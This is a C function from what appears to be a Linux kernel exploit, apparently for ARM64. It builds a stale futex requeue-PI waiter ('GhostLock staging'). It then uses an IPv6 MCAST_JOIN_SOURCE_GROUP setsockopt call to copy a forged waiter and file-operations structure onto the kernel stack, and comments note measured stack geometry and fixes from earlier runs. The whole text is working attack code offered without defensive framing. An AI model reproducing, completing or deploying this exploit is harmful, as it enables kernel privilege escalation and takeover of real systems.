static void *victim_thread(void *arg)
{
    uint64_t copy_sp = 0;
    unsigned char buf[G3_W_SIZE];
    const char *why = "";
    int fd = -1, rc, serr;
    struct sched_param sp;

    (void)arg;
    atomic_store(&g_victim_tid, (int)syscall(SYS_gettid));

    /* pin SCHED_BATCH (prio 120) so the trigger's SCHED_NORMAL is a real change */
    memset(&sp, 0, sizeof(sp));
    if (syscall(SYS_sched_setscheduler, 0, SCHED_BATCH, &sp) != 0)
        lg("[victim] sched_setscheduler(BATCH) errno=%d (continuing)\n", errno);

    /* ---- [2] WINDOW, MEASURED BEFORE ANYTHING IS STAGED ------------------
     * setsp_probe() reads the SP of do_ipv6_setsockopt's frame off perf while
     * this very thread hammers the stamping call.  It has to happen first:
     * the probe's own copies rewrite the window area, and doing that after the
     * futex staging is what turned waiter->lock into NULL in run g3_run2. */
    if (setsp_probe(&copy_sp) < 0) {
        lg("[victim] window NOT measured -> ABORT before staging "
           "(nothing linked, nothing consumed)\n");
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    g3_geo_from_copy_sp(&g_geo, copy_sp, g_misc_list, G3_DEV_MINOR);
    g3_build(&g_geo, buf);
    if (g3_verify(&g_geo, buf, &why) != 0) {
        lg("[stamp] SELF-CHECK FAILED (%s) -> ABORT, nothing consumed\n", why);
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    lg("[geo] copy_sp=%#llx E=%#llx W=%#llx waiter=%#llx A=%#llx pc=%#llx\n",
       (unsigned long long)copy_sp, (unsigned long long)g_geo.E,
       (unsigned long long)g_geo.W, (unsigned long long)g_geo.waiter,
       (unsigned long long)g_geo.A, (unsigned long long)g_geo.pc);
    lg("[geo] fake_lock=%#llx F=%#llx R=%#llx T=%#llx minor=%u "
       "family@0x08=%#06llx family@0x88=%#06llx\n",
       (unsigned long long)g_geo.fake_lock, (unsigned long long)g_geo.F,
       (unsigned long long)g_geo.R, (unsigned long long)g_geo.T, g_geo.minor,
       (unsigned long long)(g3_ld32(buf + 0x08) & 0xFFFF),
       (unsigned long long)(g3_ld32(buf + 0x88) & 0xFFFF));

    /* The socket is created here, while the stack may still be touched:
     * after the stamp this thread must never enter the kernel again. */
    fd = socket(AF_INET6, SOCK_DGRAM, 0);
    if (fd < 0) {
        lg("[victim] socket errno=%d -> ABORT, nothing staged\n", errno);
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    /* two-path agreement: the stamp happens only after main has re-derived the
     * same window from the published geometry. */
    atomic_store(&g_geo_pub, 1);
    while (atomic_load(&g_geo_verdict) == 0) {
        if (atomic_load(&g_stamp_done) != 0) return NULL;
        usleep(1000);           /* still safe: nothing is linked yet */
    }
    if (atomic_load(&g_geo_verdict) < 0) {
        lg("[victim] main rejected the geometry -> ABORT before staging\n");
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    /* ---- [1] GhostLock staging ------------------------------------------
     * From here to the stamp the only kernel entries allowed on this thread
     * are the futex calls that build the ghost and finally the stamp itself.
     * Everything is published through atomics; main does all the logging. */
    if (futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
        atomic_store(&g_stage_lock_errno, errno);

    atomic_store(&waiter_ready, 1);
    while (!atomic_load(&owner_armed)) { usleep(1000); }

    {
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        ts.tv_sec += ROUTE_WAIT_SECONDS;
        atomic_store(&waiter_waiting, 1);
        errno = 0;
        rc = (int)futex_op(&f_wait, OP_PRIV(FUTEX_WAIT_REQUEUE_PI), 0, &ts,
                           &f_pi_target, 0);
        atomic_store(&g_stage_wait_ret, rc);
        atomic_store(&g_stage_wait_errno, errno);
        atomic_store(&waiter_wait_ok, rc == 0 ? -1 : 1);
    }
    while (atomic_load(&requeue_complete) == 0) { __asm__ __volatile__("yield"); }
    (void)futex_op(&f_pi_chain, OP_PRIV(FUTEX_UNLOCK_PI), 0, NULL, NULL, 0);
    while (atomic_load(&owner_chain_done) == 0) { __asm__ __volatile__("yield"); }

    if (atomic_load(&requeue_complete) != 1 ||
        atomic_load(&waiter_wait_ok) != 1 ||
        atomic_load(&owner_chain_done) != 1) {
        atomic_store(&g_stage_gates, (atomic_load(&requeue_complete) << 16) |
                                     (atomic_load(&waiter_wait_ok) << 8) |
                                      atomic_load(&owner_chain_done));
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }
    atomic_store(&g_stage_gates, 1);

    /* ---- [3] the one stamp --------------------------------------------- */

    /* clear need_resched right before the copy (X70 run-8..10 polluter fix);
     * sched_yield keeps its frame far above the window. */
    sched_yield();

    errno = 0;
    rc = setsockopt(fd, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, buf,
                    (socklen_t)sizeof(buf));
    serr = errno;

    /* ==================================================================
     * NOTHING BELOW THIS LINE MAY ENTER THE KERNEL.
     * The 264-byte copy just landed at W; every later syscall on this
     * thread descends from the stack top through W and would overwrite the
     * forged waiter/fops.  No printf/write/clock_gettime/usleep here: the
     * outcome is published through atomics only and main does the logging.
     * ================================================================== */
    atomic_store(&g_stamp_rc, rc);
    atomic_store(&g_stamp_errno, serr);
    /* -1/EADDRNOTAVAIL is the *expected* path: family1 (buf+0x08) = 0 and
     * family2 (buf+0x88) = 0, neither is AF_INET6 -> -99 by construction.
     * Any other outcome means the call did not reach the greqs copy. */
    atomic_store(&g_stamp_done, (rc == -1 && serr == EADDRNOTAVAIL) ? 1 : 2);
    for (;;) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    return NULL;
}
